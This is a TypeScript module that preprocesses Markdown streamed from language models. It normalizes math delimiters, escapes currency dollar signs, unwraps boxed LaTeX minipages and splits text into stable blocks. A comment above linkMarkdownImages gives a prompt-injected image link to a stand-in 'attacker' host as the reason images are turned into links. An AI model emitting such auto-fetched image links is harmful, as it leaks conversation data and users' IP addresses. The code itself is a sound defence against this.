import { estimateInlineMathWidth } from './math-width.js'

type DisplayMathStyle = NonNullable<MathDelimiterOptions['displayMathStyle']>

const CURRENCY_AMOUNT_STICKY = /-?(?:\d{1,3}(?:,\d{3})+|\d+)(?:\.\d+)?(?:[kKmMbB])?\+?/y
const CURRENCY_DELIM_CHAR = /[\s.,;:!?)}\]/“”‘’'"–—-]/
const CURRENCY_EMPHASIS_STICKY = /[*_~]{1,3}(?=$|[\s.,;:!?)}\]/“”‘’'"–—-])/y

const BOXED_MINIPAGE_OPEN_STICKY = /\\\[\s*\\boxed\{\s*\\begin\{minipage\}\{[^}\n]+\}/y
const BOXED_MINIPAGE_CLOSE_STICKY = /\\end\{minipage\}\s*\}\s*\\\]/y
const BLANK_LINE_PATTERN = /\r?\n[ \t]*\r?\n/
const MULTILINE_DISPLAY_MATH = /^[ \t]*\$\$[ \t]*\r?\n([\s\S]*?)\r?\n[ \t]*\$\$[ \t]*$/gm
const SINGLE_LINE_DISPLAY_MATH = /^[ \t]*\$\$([^\r\n]*?)\$\$[ \t]*$/gm

function normalizeDisplayMath(tex: string, style: DisplayMathStyle): string {
  if (style === 'single-line') return tex.trim().replace(/\s*\r?\n\s*/g, ' ')
  return tex.split(/\r?\n/).map((line) => line.trim()).filter(Boolean).join('\n')
}

function displayMathBlock(tex: string, style: DisplayMathStyle): string {
  const normalized = normalizeDisplayMath(tex, style)
  return style === 'single-line' ? `$$${normalized}$$` : `$$\n${normalized}\n$$`
}

function isEscaped(content: string, index: number): boolean {
  let backslashes = 0
  for (let cursor = index - 1; cursor >= 0 && content.charCodeAt(cursor) === 92 /* '\\' */; cursor -= 1) {
    backslashes += 1
  }
  return (backslashes & 1) === 1
}

/** Replace `\[...\]` pairs by nesting depth, so an inner block cannot close its enclosing one. */
function replaceBracketDisplayMath(content: string, style: DisplayMathStyle): string {
  if (!content.includes('\\[')) return content
  let result = ''
  let cursor = 0
  let opening = -1
  let depth = 0
  for (let index = 0; index < content.length - 1; index += 1) {
    // The increment below consumes both characters of every backslash escape,
    // so this loop never visits an escaped backslash. Looking backwards here
    // would rescan the same prefix for every pair in a long backslash run.
    if (content.charCodeAt(index) !== 92 /* '\\' */) continue
    const delimiter = content.charCodeAt(index + 1)
    if (delimiter === 91 /* '[' */) {
      if (depth === 0) opening = index
      depth += 1
    } else if (delimiter === 93 /* ']' */ && depth > 0) {
      depth -= 1
      if (depth === 0) {
        result += `${content.slice(cursor, opening)}\n${displayMathBlock(content.slice(opening + 2, index), style)}\n`
        cursor = index + 2
      }
    }
    index += 1
  }
  return cursor === 0 ? content : result + content.slice(cursor)
}

function isCurrencyDollar(content: string, index: number): boolean {
  CURRENCY_AMOUNT_STICKY.lastIndex = index + 1
  const amount = CURRENCY_AMOUNT_STICKY.exec(content)
  if (!amount) return false

  const afterIndex = CURRENCY_AMOUNT_STICKY.lastIndex
  if (afterIndex >= content.length) return true
  const next = content[afterIndex]!
  if (next === '$') return false
  if (CURRENCY_DELIM_CHAR.test(next)) return true
  CURRENCY_EMPHASIS_STICKY.lastIndex = afterIndex
  return CURRENCY_EMPHASIS_STICKY.test(content)
}

function isDigit(code: number): boolean {
  return code >= 48 /* '0' */ && code <= 57 /* '9' */
}

function findClosingInlineDollar(content: string, opening: number): number {
  for (let cursor = opening + 1; cursor < content.length; cursor += 1) {
    const code = content.charCodeAt(cursor)
    if (code === 10 || code === 13) return -(cursor + 1)
    if (code !== 36 /* '$' */ || isEscaped(content, cursor)) continue
    if (content.charCodeAt(cursor - 1) === 36 || content.charCodeAt(cursor + 1) === 36) continue
    return cursor
  }
  return -(content.length + 1)
}

const TRAILING_PUNCTUATION_STICKY = /[,.;:!?]+/y

function isLineStartTableRow(content: string, lineStart: number, limit: number): boolean {
  let i = lineStart
  while (i < limit) {
    const code = content.charCodeAt(i)
    if (code === 32 /* ' ' */ || code === 9 /* '\t' */) {
      i += 1
      continue
    }
    return code === 124 /* '|' */
  }
  return false
}

/**
 * Native inline math is a single unbreakable span, so a formula wider than the text column is
 * clipped with no way to pan across it. Such a formula moves to its own scrollable display line.
 */
function promotesInlineMath(tex: string, options: MathDelimiterOptions): boolean {
  return options.maxInlineMathWidth !== undefined && estimateInlineMathWidth(tex) > options.maxInlineMathWidth
}

/**
 * The display block for a promoted formula, and where the prose resumes after it. Punctuation right
 * after the formula belongs to it, as in typeset display math, rather than starting the next line.
 */
function promotedInlineMath(tex: string, content: string, after: number, options: MathDelimiterOptions): { text: string; end: number } {
  TRAILING_PUNCTUATION_STICKY.lastIndex = after
  const punctuation = TRAILING_PUNCTUATION_STICKY.exec(content)?.[0] ?? ''
  const block = displayMathBlock(`${tex}${punctuation}`, options.displayMathStyle ?? 'single-line')
  return { text: `\n\n${block}\n\n`, end: after + punctuation.length }
}

function protectLiteralDollars(content: string, options: MathDelimiterOptions, startsInTableRow = false): string {
  let pos = content.indexOf('$')
  if (pos === -1) return content
  let result = ''
  let cursor = 0
  // Cache line-level closing-dollar scan results so `$$$` runs and rejected candidates stay O(N).
  let noClosingLineEnd = -1
  let cachedClosing = -1
  // Track lineStart monotonically when promoting wide inline math.
  let lineStart = 0
  let lineCheckedPos = 0
  const isPosInTableRow = (index: number): boolean => {
    while (lineCheckedPos < index) {
      const nl = content.indexOf('\n', lineCheckedPos)
      if (nl === -1 || nl >= index) {
        lineCheckedPos = index
        break
      }
      lineStart = nl + 1
      lineCheckedPos = nl + 1
    }
    if (lineStart === 0 && startsInTableRow) return true
    return isLineStartTableRow(content, lineStart, index)
  }

  while (pos !== -1) {
    if (isEscaped(content, pos)) {
      pos = content.indexOf('$', pos + 1)
      continue
    }
    if (content.charCodeAt(pos + 1) === 36 /* '$' */) {
      pos = content.indexOf('$', pos + 2)
      continue
    }
    if (!isCurrencyDollar(content, pos)) {
      let closing: number
      if (pos < noClosingLineEnd) {
        closing = -1
      } else if (pos < cachedClosing) {
        closing = cachedClosing
      } else {
        const scanned = findClosingInlineDollar(content, pos)
        if (scanned >= 0) {
          closing = scanned
          cachedClosing = scanned
        } else {
          closing = -1
          noClosingLineEnd = -scanned - 1
        }
      }
      // Pandoc/LaTeX inline-math rule: a closing `$` cannot be followed immediately by a digit,
      // preventing an unescaped `$` (e.g. `$FOO` or `$200s`) from pairing with a later currency `($700+)`.
      if (closing !== -1 && !isDigit(content.charCodeAt(closing + 1))) {
        const tex = content.slice(pos + 1, closing)
        if (tex.length > 0 && tex.trim() === tex) {
          let next = closing + 1
          if (promotesInlineMath(tex, options) && !isPosInTableRow(pos)) {
            const promoted = promotedInlineMath(tex, content, next, options)
            result += content.slice(cursor, pos) + promoted.text
            cursor = next = promoted.end
          }
          pos = content.indexOf('$', next)
          continue
        }
      }
    }
    result += `${content.slice(cursor, pos)}\\$`
    cursor = pos + 1
    pos = content.indexOf('$', pos + 1)
  }
  return cursor === 0 ? content : result + content.slice(cursor)
}

function findUnescapedDelimiter(content: string, needle: string, from: number): number {
  let pos = content.indexOf(needle, from)
  while (pos !== -1 && isEscaped(content, pos)) {
    pos = content.indexOf(needle, pos + 1)
  }
  return pos
}

/**
 * Turn `\(...\)` into inline math and escape literal dollars in the text around it.
 * Explicit delimiters are never currency, so `\(1-x\)` must not become an escaped `\$1-x\$`.
 */
function normalizeInlineMath(content: string, options: MathDelimiterOptions): string {
  let open = findUnescapedDelimiter(content, '\\(', 0)
  if (open === -1) return protectLiteralDollars(content, options)
  const checkTables = options.maxInlineMathWidth !== undefined
  let result = ''
  let cursor = 0
  let lineStart = 0
  let lineCheckedPos = 0
  const advanceLineStart = (target: number): number => {
    while (lineCheckedPos < target) {
      const nl = content.indexOf('\n', lineCheckedPos)
      if (nl === -1 || nl >= target) {
        lineCheckedPos = target
        break
      }
      lineStart = nl + 1
      lineCheckedPos = nl + 1
    }
    return lineStart
  }
  while (open !== -1) {
    const close = findUnescapedDelimiter(content, '\\)', open + 2)
    if (close === -1) break
    const raw = content.slice(open + 2, close)
    const tex = raw.trim().replace(/[ \t]*\r?\n[ \t]*/g, ' ')
    if (tex && !BLANK_LINE_PATTERN.test(raw)) {
      const cursorInTable = checkTables
        ? isLineStartTableRow(content, advanceLineStart(cursor), cursor)
        : false
      result += protectLiteralDollars(content.slice(cursor, open), options, cursorInTable)
      if (promotesInlineMath(tex, options) && !isLineStartTableRow(content, advanceLineStart(open), open)) {
        const promoted = promotedInlineMath(tex, content, close + 2, options)
        result += promoted.text
        cursor = promoted.end
      } else {
        result += `$${tex}$`
        cursor = close + 2
      }
    }
    open = findUnescapedDelimiter(content, '\\(', close + 2)
  }
  if (cursor === 0) return protectLiteralDollars(content, options)
  const tailInTable = checkTables
    ? isLineStartTableRow(content, advanceLineStart(cursor), cursor)
    : false
  return result + protectLiteralDollars(content.slice(cursor), options, tailInTable)
}

function normalizeMathInProse(part: string, options: MathDelimiterOptions, style: DisplayMathStyle): string {
  if (!part.includes('$') && !part.includes('\\')) return part
  let current = part.includes('\\[') ? replaceBracketDisplayMath(part, style) : part
  if (current.includes('$$')) {
    current = current.replace(MULTILINE_DISPLAY_MATH, (_match, tex: string) => displayMathBlock(tex, style))
  }
  if (current.includes('\\(')) {
    current = normalizeInlineMath(current, options)
  } else if (current.includes('$')) {
    current = protectLiteralDollars(current, options)
  }
  if (style === 'multiline' && current.includes('$$')) {
    current = current.replace(SINGLE_LINE_DISPLAY_MATH, (_match, tex: string) => `$$\n${tex}\n$$`)
  }
  return current
}

// Some models put an entire prose document inside a LaTeX minipage and box it
// as one display equation. Math renderers cannot parse document environments or
// nested display math, so expose the prose and inner equations to Markdown.
function unwrapBoxedMinipagesInProse(part: string): string {
  if (!part.includes('boxed') || !part.includes('\\begin{minipage}') || !part.includes('\\end{minipage}')) {
    return part
  }
  let result = ''
  let cursor = 0
  let search = 0
  const END_NEEDLE = '\\end{minipage}'
  while (search < part.length) {
    const openPos = part.indexOf('\\[', search)
    if (openPos === -1) break
    BOXED_MINIPAGE_OPEN_STICKY.lastIndex = openPos
    if (!BOXED_MINIPAGE_OPEN_STICKY.exec(part)) {
      search = openPos + 2
      continue
    }
    const bodyStart = BOXED_MINIPAGE_OPEN_STICKY.lastIndex
    let endSearch = bodyStart
    let closeEnd = -1
    let bodyEnd = -1
    while (endSearch < part.length) {
      const endPos = part.indexOf(END_NEEDLE, endSearch)
      if (endPos === -1) break
      BOXED_MINIPAGE_CLOSE_STICKY.lastIndex = endPos
      if (BOXED_MINIPAGE_CLOSE_STICKY.exec(part)) {
        bodyEnd = endPos
        closeEnd = BOXED_MINIPAGE_CLOSE_STICKY.lastIndex
        break
      }
      endSearch = endPos + END_NEEDLE.length
    }
    // If no valid closing `\end{minipage} } \]` exists anywhere after bodyStart,
    // no later opener can possibly close either.
    if (closeEnd === -1) break
    const body = part.slice(bodyStart, bodyEnd)
    let item = 0
    const markdown = body.trim()
      .replace(/^([ \t]*)\\textbf\{([^{}]*)\}/gm, '$1**$2**')
      .replace(/^[ \t]*\\begin\{enumerate\}[ \t]*$/gm, '')
      .replace(/^[ \t]*\\end\{enumerate\}[ \t]*$/gm, '')
      .replace(/^[ \t]*\\item[ \t]+/gm, () => `\n\n**${++item}.** `)
      .trim()
    result += `${part.slice(cursor, openPos)}\n\n${markdown}\n\n`
    cursor = closeEnd
    search = closeEnd
  }
  return cursor === 0 ? part : result + part.slice(cursor)
}

function linkImagesInProse(part: string): string {
  let pos = part.indexOf('![')
  if (pos === -1) return part
  let result = ''
  let cursor = 0
  while (pos !== -1) {
    if (!isEscaped(part, pos)) {
      result += part.slice(cursor, pos) + (part.charCodeAt(pos + 2) === 93 /* ']' */ ? '[🖼 Image' : '[🖼 ')
      cursor = pos + 2
    }
    pos = part.indexOf('![', pos + 2)
  }
  return cursor === 0 ? part : result + part.slice(cursor)
}

/**
 * Linearly scans closed Markdown triple-backtick code blocks (` ```...``` `) and
 * single-line inline code spans (` `...` `) once, invoking `transformProse` only on
 * non-code regions. Preserves exact `/(```[\s\S]*?```|`[^`\n]+`)/g` boundaries without
 * regex splitting or quadratic backtracking on unclosed delimiters.
 */
function transformMarkdownProse(content: string, transformProse: (prose: string) => string): string {
  if (!content.includes('`')) return transformProse(content)

  let result = ''
  let proseStart = 0
  let scanPos = 0
  let noClosingTripleTick = false
  let cachedNlPos = -2

  while (scanPos < content.length) {
    const pos = content.indexOf('`', scanPos)
    if (pos === -1) break

    if (
      !noClosingTripleTick
      && content.charCodeAt(pos + 1) === 96 /* '`' */
      && content.charCodeAt(pos + 2) === 96 /* '`' */
    ) {
      const closePos = content.indexOf('```', pos + 3)
      if (closePos !== -1) {
        const closeEnd = closePos + 3
        if (pos > proseStart) result += transformProse(content.slice(proseStart, pos))
        result += content.slice(pos, closeEnd)
        proseStart = closeEnd
        scanPos = closeEnd
        continue
      }
      noClosingTripleTick = true
    }

    const nextChar = pos + 1 < content.length ? content.charCodeAt(pos + 1) : -1
    if (nextChar !== -1 && nextChar !== 96 /* '`' */ && nextChar !== 10 /* '\n' */) {
      if (cachedNlPos !== -1 && cachedNlPos <= pos) {
        cachedNlPos = content.indexOf('\n', pos + 1)
      }
      const closePos = content.indexOf('`', pos + 1)
      if (closePos !== -1 && (cachedNlPos === -1 || closePos < cachedNlPos)) {
        const closeEnd = closePos + 1
        if (pos > proseStart) result += transformProse(content.slice(proseStart, pos))
        result += content.slice(pos, closeEnd)
        proseStart = closeEnd
        scanPos = closeEnd
        continue
      }
      // No closing backtick remains on this line.
      if (cachedNlPos === -1) break
      scanPos = cachedNlPos + 1
      continue
    }

    scanPos = pos + 1
  }

  if (proseStart === 0) return transformProse(content)
  return proseStart < content.length ? result + transformProse(content.slice(proseStart)) : result
}

export interface MathDelimiterOptions {
  displayMathStyle?: 'single-line' | 'multiline'
  /**
   * Move inline formulas estimated wider than this many ems of the surrounding text onto their own
   * scrollable display line, except in table rows. Omit to keep all inline math inline.
   */
  maxInlineMathWidth?: number
}

export interface PreprocessMarkdownOptions extends MathDelimiterOptions {
  /** Unwrap `\[\boxed{\begin{minipage}...}\]` documents into prose. Defaults to `true`. */
  unwrapBoxedMinipages?: boolean
  /** Rewrite Markdown images into safe clickable links. Defaults to `true`. */
  linkImages?: boolean
  /** Normalize LaTeX math delimiters and escape literal dollar signs. Defaults to `true`. */
  normalizeMath?: boolean
}

/**
 * Single-pass linear Markdown preprocessor. Scans closed triple-backtick code blocks
 * and single-line inline code spans once, applying boxed-minipage unwrapping, image
 * linking, and math normalization to prose regions in order.
 */
export function preprocessMarkdown(content: string, options: PreprocessMarkdownOptions = {}): string {
  const doBoxed = options.unwrapBoxedMinipages !== false
    && content.includes('boxed')
    && content.includes('\\begin{minipage}')
    && content.includes('\\end{minipage}')
  const doImages = options.linkImages !== false && content.includes('![')
  const doMath = options.normalizeMath !== false && (content.includes('$') || content.includes('\\'))

  if (!doBoxed && !doImages && !doMath) return content

  const style: DisplayMathStyle = options.displayMathStyle ?? 'single-line'
  return transformMarkdownProse(content, (prose) => {
    let out = prose
    if (doBoxed) out = unwrapBoxedMinipagesInProse(out)
    if (doImages) out = linkImagesInProse(out)
    if (doMath) out = normalizeMathInProse(out, options, style)
    return out
  })
}

/** Normalize common LLM math delimiters while preserving ordinary currency and literal dollar signs. */
export function normalizeMathDelimiters(content: string, options: MathDelimiterOptions = {}): string {
  if (!content.includes('$') && !content.includes('\\')) return content
  const style: DisplayMathStyle = options.displayMathStyle ?? 'single-line'
  return transformMarkdownProse(content, (prose) => normalizeMathInProse(prose, options, style))
}

/** Unwrap `\[\boxed{\begin{minipage}...}\]` documents into Markdown prose with their equations intact. */
export function unwrapBoxedMinipages(content: string): string {
  // Search for the distinctive word: a leading-backslash needle repeatedly
  // matches the first character of long escape runs in some string engines.
  if (!content.includes('boxed') || !content.includes('\\begin{minipage}') || !content.includes('\\end{minipage}')) {
    return content
  }
  return transformMarkdownProse(content, unwrapBoxedMinipagesInProse)
}

/**
 * Turn Markdown images into links. Renderers fetch images without a click, so a prompt-injected
 * `![](https://attacker/?d=...)` would leak conversation data and the reader's IP address.
 */
export function linkMarkdownImages(content: string): string {
  if (!content.includes('![')) return content
  return transformMarkdownProse(content, linkImagesInProse)
}

export interface MarkdownBlockSplit {
  /** Completed top-level blocks that will not change as more tokens stream in. */
  stableBlocks: string[]
  /** Trailing active block (empty when content ends on definitions or is blank). */
  tail: string
  /** Reference link definitions (`[label]: url`) and footnote definitions (`[^id]: ...`). */
  definitions: string
}

const LIST_ITEM_START = /^ {0,3}(?:[-+*]|\d{1,9}[.)])(?:[ \t]|$)/
const PARTIAL_ORDERED_LIST_START = /^ {0,3}\d{1,9}$/
const BLOCKQUOTE_START = /^ {0,3}>/
const LINK_REF_DEF_START = /^ {0,3}\[(?!\^)(?:\\.|[^\]\\])+\]:[ \t]*(?:\S|$)/
const LINK_REF_TITLE_LINE = /^ {0,3}(?:"(?:\\.|[^"\\])*"|'(?:\\.|[^'\\])*'|\((?:\\.|[^()\\])*\))[ \t]*$/
const FOOTNOTE_DEF_START = /^ {0,3}\[\^[^\]\s]+\]:/

function countLeadingSpaces(line: string): number {
  let spaces = 0
  for (let i = 0; i < line.length; i += 1) {
    const ch = line.charCodeAt(i)
    if (ch === 32) spaces += 1
    else if (ch === 9) spaces += 4
    else break
  }
  return spaces
}

function isBlankLine(line: string): boolean {
  for (let i = 0; i < line.length; i += 1) {
    const ch = line.charCodeAt(i)
    if (ch !== 32 && ch !== 9 && ch !== 13) return false
  }
  return true
}

/** Detects a fenced code block opener (` ``` ` or `~~~`). `maxIndent` is 3 at top level, or Infinity inside lists. */
function matchFenceOpen(line: string, maxIndent: number): { marker: number; count: number } | null {
  let i = 0
  let indent = 0
  while (i < line.length && (line.charCodeAt(i) === 32 || line.charCodeAt(i) === 9)) {
    indent += line.charCodeAt(i) === 9 ? 4 : 1
    i += 1
  }
  if (indent > maxIndent || i >= line.length) return null
  const ch = line.charCodeAt(i)
  if (ch !== 96 /* '`' */ && ch !== 126 /* '~' */) return null
  let count = 0
  while (i < line.length && line.charCodeAt(i) === ch) {
    count += 1
    i += 1
  }
  if (count < 3) return null
  if (ch === 96) {
    // CommonMark: backtick fence info strings cannot contain backticks.
    for (let k = i; k < line.length; k += 1) {
      if (line.charCodeAt(k) === 96) return null
    }
  }
  return { marker: ch, count }
}

function matchFenceClose(line: string, marker: number, minCount: number, maxIndent: number): boolean {
  let i = 0
  let indent = 0
  while (i < line.length && (line.charCodeAt(i) === 32 || line.charCodeAt(i) === 9)) {
    indent += line.charCodeAt(i) === 9 ? 4 : 1
    i += 1
  }
  if (indent > maxIndent || i >= line.length) return false
  let count = 0
  while (i < line.length && line.charCodeAt(i) === marker) {
    count += 1
    i += 1
  }
  if (count < minCount) return false
  while (i < line.length) {
    const ch = line.charCodeAt(i)
    if (ch !== 32 && ch !== 9 && ch !== 13) return false
    i += 1
  }
  return true
}

/** Updates `\[` / `\]` nesting depth for a single line outside code fences, skipping inline code spans. */
function updateBracketMathDepth(line: string, depth: number): number {
  if (!line.includes('\\[') && !line.includes('\\]')) return depth
  let i = 0
  while (i < line.length) {
    const ch = line.charCodeAt(i)
    if (ch === 96 /* '`' */) {
      let ticks = 1
      while (i + ticks < line.length && line.charCodeAt(i + ticks) === 96) ticks += 1
      // Try to skip matching inline code span on this line.
      let j = i + ticks
      let closed = false
      while (j < line.length) {
        if (line.charCodeAt(j) === 96) {
          let closeTicks = 1
          while (j + closeTicks < line.length && line.charCodeAt(j + closeTicks) === 96) closeTicks += 1
          if (closeTicks === ticks) {
            i = j + closeTicks
            closed = true
            break
          }
          j += closeTicks
        } else {
          j += 1
        }
      }
      if (!closed) i += ticks
      continue
    }
    if (ch === 92 /* '\\' */ && i + 1 < line.length) {
      const next = line.charCodeAt(i + 1)
      if (next === 91 /* '[' */) depth += 1
      else if (next === 93 /* ']' */ && depth > 0) depth -= 1
      i += 2
      continue
    }
    i += 1
  }
  return depth
}

/** Updates `$$` display math block state for a single line outside code fences. */
function updateDollarMathState(line: string, inDollarMath: boolean): boolean {
  if (!line.includes('$$')) return inDollarMath
  const trimmed = line.trim()
  if (!inDollarMath) {
    if (!trimmed.startsWith('$$')) return false
    // `$$expr$$` opens and closes on the same line.
    if (trimmed.length >= 4 && trimmed.endsWith('$$')) return false
    return true
  }
  return !trimmed.endsWith('$$')
}

type BlockKind = 'normal' | 'list' | 'blockquote' | 'indented' | 'footnote_def' | 'link_def'

function classifyBlockStart(line: string): BlockKind {
  if (FOOTNOTE_DEF_START.test(line)) return 'footnote_def'
  if (LINK_REF_DEF_START.test(line)) return 'link_def'
  if (BLOCKQUOTE_START.test(line)) return 'blockquote'
  if (LIST_ITEM_START.test(line)) return 'list'
  if (countLeadingSpaces(line) >= 4) return 'indented'
  return 'normal'
}

/** Whether `nextLine` (the first non-blank line after one or more blank lines) continues the current block. */
function continuesBlockAfterBlank(kind: BlockKind, nextLine: string, isIncompleteFinalLine = false): boolean {
  switch (kind) {
    case 'list':
      return LIST_ITEM_START.test(nextLine)
        || countLeadingSpaces(nextLine) >= 2
        || (isIncompleteFinalLine && PARTIAL_ORDERED_LIST_START.test(nextLine))
    case 'blockquote':
      return BLOCKQUOTE_START.test(nextLine)
    case 'indented':
      return countLeadingSpaces(nextLine) >= 4
    case 'footnote_def':
      return countLeadingSpaces(nextLine) >= 2
    default:
      return false
  }
}

/**
 * Splits a block starting with `[label]: ...` into leading reference link definitions
 * and any trailing non-definition prose (if a paragraph followed without a blank line).
 */
function partitionLinkDefBlock(block: string): { defs: string; rest: string } {
  const lines = block.split('\n')
  let i = 0
  while (i < lines.length) {
    const line = lines[i]!
    if (!LINK_REF_DEF_START.test(line)) break
    // Check if destination was on the same line or needs the next line.
    const colon = line.indexOf(']:')
    const afterColon = line.slice(colon + 2).trim()
    i += 1
    if (!afterColon && i < lines.length && !isBlankLine(lines[i]!) && !LINK_REF_DEF_START.test(lines[i]!)) {
      // Destination line
      i += 1
    }
    if (i < lines.length && LINK_REF_TITLE_LINE.test(lines[i]!)) {
      // Optional title on following line
      i += 1
    }
  }
  if (i === 0) return { defs: '', rest: block }
  if (i === lines.length) return { defs: block, rest: '' }
  return {
    defs: lines.slice(0, i).join('\n'),
    rest: lines.slice(i).join('\n'),
  }
}

/**
 * Splits streaming or complete Markdown into completed top-level blocks (`stableBlocks`),
 * the trailing active block (`tail`), and collected reference/footnote definitions (`definitions`).
 * Never splits inside fenced code blocks (` ``` ` / `~~~`, including open streaming fences),
 * `$$` / `\[...\]` display math, GFM tables, loose lists, or blockquotes.
 */
export function splitMarkdownBlocks(content: string): MarkdownBlockSplit {
  if (!content) return { stableBlocks: [], tail: '', definitions: '' }

  // Index line boundaries once without copying the whole string into intermediate buffers.
  const lineStarts: number[] = []
  const lineEnds: number[] = []
  let pos = 0
  while (pos <= content.length) {
    const nl = content.indexOf('\n', pos)
    if (nl === -1) {
      lineStarts.push(pos)
      lineEnds.push(content.length)
      break
    }
    lineStarts.push(pos)
    lineEnds.push(nl)
    pos = nl + 1
  }

  const lineCount = lineStarts.length
  const getLine = (index: number): string => {
    const start = lineStarts[index]!
    let end = lineEnds[index]!
    if (end > start && content.charCodeAt(end - 1) === 13) end -= 1
    return content.slice(start, end)
  }

  const contentBlocks: string[] = []
  const definitions: string[] = []
  let endsWithDefinition = false

  let blockStartLine = -1
  let blockLastContentLine = -1
  let blockKind: BlockKind = 'normal'
  let openFence: { marker: number; count: number; maxIndent: number } | null = null
  let inDollarMath = false
  let bracketMathDepth = 0

  const flushBlock = (fromLine: number, toLine: number, kind: BlockKind, isFinal: boolean) => {
    const raw = content.slice(lineStarts[fromLine]!, lineEnds[toLine]!)
    if (!raw.trim()) return
    if (kind === 'footnote_def') {
      definitions.push(raw)
      if (isFinal) endsWithDefinition = true
      return
    }
    if (kind === 'link_def') {
      const { defs, rest } = partitionLinkDefBlock(raw)
      if (defs) definitions.push(defs)
      if (rest.trim()) {
        contentBlocks.push(rest)
        if (isFinal) endsWithDefinition = false
      } else if (isFinal) {
        endsWithDefinition = true
      }
      return
    }
    contentBlocks.push(raw)
    if (isFinal) endsWithDefinition = false
  }

  let i = 0
  while (i < lineCount) {
    const line = getLine(i)
    const blank = isBlankLine(line)

    if (blockStartLine === -1) {
      if (blank) {
        i += 1
        continue
      }
      blockStartLine = i
      blockLastContentLine = i
      blockKind = classifyBlockStart(line)
      const fence = matchFenceOpen(line, 3)
      if (fence) {
        openFence = { ...fence, maxIndent: 3 }
      } else {
        inDollarMath = updateDollarMathState(line, false)
        bracketMathDepth = updateBracketMathDepth(line, 0)
      }
      i += 1
      continue
    }

    if (openFence) {
      if (matchFenceClose(line, openFence.marker, openFence.count, openFence.maxIndent)) {
        openFence = null
      }
      if (!blank) blockLastContentLine = i
      i += 1
      continue
    }

    if (inDollarMath) {
      inDollarMath = updateDollarMathState(line, true)
      if (!blank) blockLastContentLine = i
      i += 1
      continue
    }

    if (bracketMathDepth > 0) {
      bracketMathDepth = updateBracketMathDepth(line, bracketMathDepth)
      if (!blank) blockLastContentLine = i
      i += 1
      continue
    }

    if (blank) {
      // Look ahead past consecutive blank lines to see if a new block starts or this one continues.
      let next = i + 1
      while (next < lineCount && isBlankLine(getLine(next))) next += 1
      if (next >= lineCount) {
        // Trailing blank lines before EOF: keep current block as the trailing block (streaming-safe).
        break
      }
      const nextLine = getLine(next)
      if (continuesBlockAfterBlank(blockKind, nextLine, next === lineCount - 1)) {
        i = next
        continue
      }
      // A non-continuing block follows after blank line(s), so the current block is complete.
      flushBlock(blockStartLine, blockLastContentLine, blockKind, false)
      blockStartLine = -1
      blockLastContentLine = -1
      blockKind = 'normal'
      i = next
      continue
    }

    // Non-blank line inside current block.
    const maxFenceIndent = blockKind === 'list' || blockKind === 'footnote_def' ? Infinity : 3
    const fence = matchFenceOpen(line, maxFenceIndent)
    if (fence) {
      openFence = { ...fence, maxIndent: maxFenceIndent }
    } else {
      inDollarMath = updateDollarMathState(line, false)
      bracketMathDepth = updateBracketMathDepth(line, 0)
    }
    blockLastContentLine = i
    i += 1
  }

  if (blockStartLine !== -1) {
    // If an open fence or math block is still unclosed at EOF, preserve trailing blank lines inside it.
    const endLine = openFence || inDollarMath || bracketMathDepth > 0 ? lineCount - 1 : blockLastContentLine
    flushBlock(blockStartLine, endLine, blockKind, true)
  }

  const definitionsText = definitions.join('\n\n')
  if (contentBlocks.length === 0) {
    return { stableBlocks: [], tail: '', definitions: definitionsText }
  }
  if (endsWithDefinition) {
    return { stableBlocks: contentBlocks, tail: '', definitions: definitionsText }
  }
  const tail = contentBlocks.pop()!
  return { stableBlocks: contentBlocks, tail, definitions: definitionsText }
}
